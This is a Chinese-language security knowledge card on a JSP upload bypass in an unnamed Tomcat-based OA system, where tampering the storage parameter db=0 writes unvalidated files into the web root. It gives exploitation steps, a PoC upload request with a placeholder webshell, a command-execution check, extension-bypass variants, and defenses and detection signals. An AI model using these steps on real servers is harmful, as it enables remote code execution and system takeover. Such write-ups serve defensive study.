---
id: web-generic-file-upload-storage-mode-param-db-filesystem-jsp
title: 上传接口存储方式参数 db 可控：从存库切到落盘，未校验后缀的 JSP 落地 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: upload-storage-mode-param-switch-filesystem-webshell
aliases:
- db=0 上传绕过
- 存储方式参数可控
- 存库改落盘
- uploadImages db 参数
- 上传模式切换 getshell
- JSP 上传落地
tags:
- web
- file-upload
- jsp
- webshell
- parameter-tampering
- java
- tomcat
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V803
  verified_at: '2026-11-15T06:14:46+08:00'
  notes: 已对照原文与全部23张图片核对：常量 FILE_UPLOADER_SAVE_FILE=0/FILE_UPLOADER_SAVE_DB=1（图09/13）、uploadImages(String db,...) 仅 isEmpty 校验（图10）、db=1 走 else-if 存 BLOB 且 viewImage?n= 回显源码不执行（图05/06/14/15）、db=0 进入 realPath=web根/upload/日期/ 分支且后缀未校验（图17/18）、Everything 搜到落地 jsp（图22）、whoami 返回 nt authority\system（图23）均一致。--force dedup_review 复核成立：既有 multipart-filename 卡为直接信任 filename 落 Web 根，本卡的默认分支存库不落地、必须篡改存储模式参数 db=0 才进入缺校验落盘分支，触发条件与利用步骤不同链。原文未标注 CMS 名称与版本，affected_versions 留空正确；未实际复现。
---

## 一句话结论

头像上传接口用客户端参数 `db` 选择存储方式（`1`=存数据库、`0`=存文件系统），默认走数据库时上传的 JSP 只作为 BLOB 不可执行；把 `db` 改成 `0` 后文件按「时间戳+随机数+原始后缀」写入 Web 根目录 `/upload/<日期>/`，后缀完全未校验，JSP webshell 落地即可执行命令（原文 Tomcat 以 SYSTEM 运行，直接拿到 `nt authority\system`）。

## 原理

- 上传函数签名形如 `uploadImages(String db, MultipartHttpServletRequest request, ...)`，`db` 来自查询参数、完全由客户端控制，服务端只判断非空，没有把它限定为服务端允许的取值。
- 常量 `FILE_UPLOADER_SAVE_FILE = "0"`（保存文件系统）与 `FILE_UPLOADER_SAVE_DB = "1"`（保存数据库）。前端默认传 `db=1`，代码走 else-if 分支把文件作为 BLOB 存入附件表，访问时通过 `func/upload/viewImage?n=...` 从数据库读取——JSP 内容不会被执行，这就是第一轮上传明明成功、却「不解析、不落地」的原因。
- 把 `db` 改为 `0` 后进入文件系统分支：`realPath = getRealPath("/") + "/upload/" + yyyyMMdd + "/"`，目录不存在则 `mkdirs`；文件名 = 上传时间 + 随机数 + 原始扩展名，扩展名由 `FileUtils.getExtend` 直接截取，无白名单/黑名单；最后 `FileCopyUtils.copy(mf.getBytes(), savefile)` 把内容原样写入。
- 落点在 Web 根目录内且 Tomcat 会编译执行 `.jsp`，上传 JSP webshell 后访问响应里回显的 `filePath` 即执行；文件路径可预测（`upload/<日期>/<时间戳+随机>.<后缀>`）。
- 根因是**安全策略依赖客户端传入的模式参数**：存库分支看似「过滤严密」，但落盘分支缺少同等的后缀与内容校验，攻击者只需切换一个参数就绕过了整体防护。

## 触发条件

- 上传接口的存储模式/类型/环境由客户端参数（`db`、`type`、`mode`、`env`、`storage` 等）决定，服务端未做取值白名单。
- 文件系统保存分支未校验扩展名/内容，且保存目录位于 Web 根内、可被 Web 容器解析（JSP/PHP/ASPX）。
- 攻击者可访问上传接口（普通账号或未授权），并能访问返回的文件路径。
- Web 容器或服务以高权限账户运行（原文为 SYSTEM），会放大危害。

## 利用步骤

1. 正常上传图片，抓包观察接口与参数：本例 `POST /func/upload/uploadImages?db=1`，multipart 含 `file`、`type`、`size` 等字段。
2. 第一轮直接上传 `test.jsp`：响应 success 且返回 `filePath`，但磁盘上找不到文件（Everything 搜索无结果），访问 viewImage 也不执行——说明文件进了数据库。
3. 审计/推测参数含义：`db=1` 存数据库、`db=0` 存文件系统；把查询参数改为 `db=0` 重传同一文件。
4. 响应返回类似 `upload/20221017/20221017224354UxBgHntS.jsp` 的路径，Everything 可在 Web 根 `upload/<日期>/` 下看到文件。
5. 访问 `http://target:8080/oa/upload/<日期>/<文件>.jsp?cmd=whoami`，原文返回 `nt authority\system`，确认命令执行。

## PoC

```http
POST /func/upload/uploadImages?db=0 HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file"; filename="test.jsp"
Content-Type: image/png

<%@ page import="java.util.*" %><% /* JSP webshell，如 cmd 参数执行 */ %>
------x--
```

响应回显路径：

```json
{"success":true,"msg":"操作成功","attributes":{"filePath":"upload/20221017/20221017224354UxBgHntS.jsp","saveName":"20221017224354UxBgHntS"}}
```

访问 `.../upload/20221017/20221017224354UxBgHntS.jsp?cmd=whoami` 返回 `nt authority\system`。

## 变体与关联

- 同类「客户端选模式」参数：`saveType`、`storage`、`bucket`、`isLocal`、`env` 等，任一分支校验缺失都可能复现；审计时应把所有分支的校验对齐。
- 落盘分支若有后缀校验，可尝试大小写/双后缀/.jspx/分号与空格截断等绕过，参考 [[web-generic-file-upload-blacklist-double-write-bypass]]、[[web-generic-file-upload-apache-alternate-php-extension]]。
- 若文件只能存库，可寻找数据库读取接口（如 `viewImage`）配合文件包含或反序列化；存库型附件本身也可能成为二次利用点。
- 与 [[web-generic-file-upload-crm-sendfile-jsp-preserve-suffix]]、[[web-generic-file-upload-mes-uploadfilename-arbitrary-jsp]] 的区别：本卡的关键不是后缀变形，而是通过模式参数切换到一个校验缺失的存储分支。
- 上传内容与 Content-Type 伪造的通用前提见 [[web-generic-file-upload-content-type-trust-bypass]]。

## 检测与防御

- 服务端固定存储策略，禁止客户端参数决定存库/落盘；若必须可配置，对参数做枚举白名单并让所有分支共用同一套校验。
- 上传文件校验真实类型与内容（magic bytes、图片解码），扩展名使用白名单并重命名；落盘目录放在 Web 根之外，或禁止脚本解析、强制下载。
- Web 容器以最小权限账户运行，避免 SYSTEM/root；上传目录不可执行。
- 检测：上传请求 query/body 中出现 `db`、`mode`、`storage`、`saveType` 等模式参数且取值异常；上传响应返回 Web 根内可访问路径；`upload/` 目录出现 `.jsp` 等脚本文件；Web 进程派生 `cmd.exe`/`whoami` 等命令。
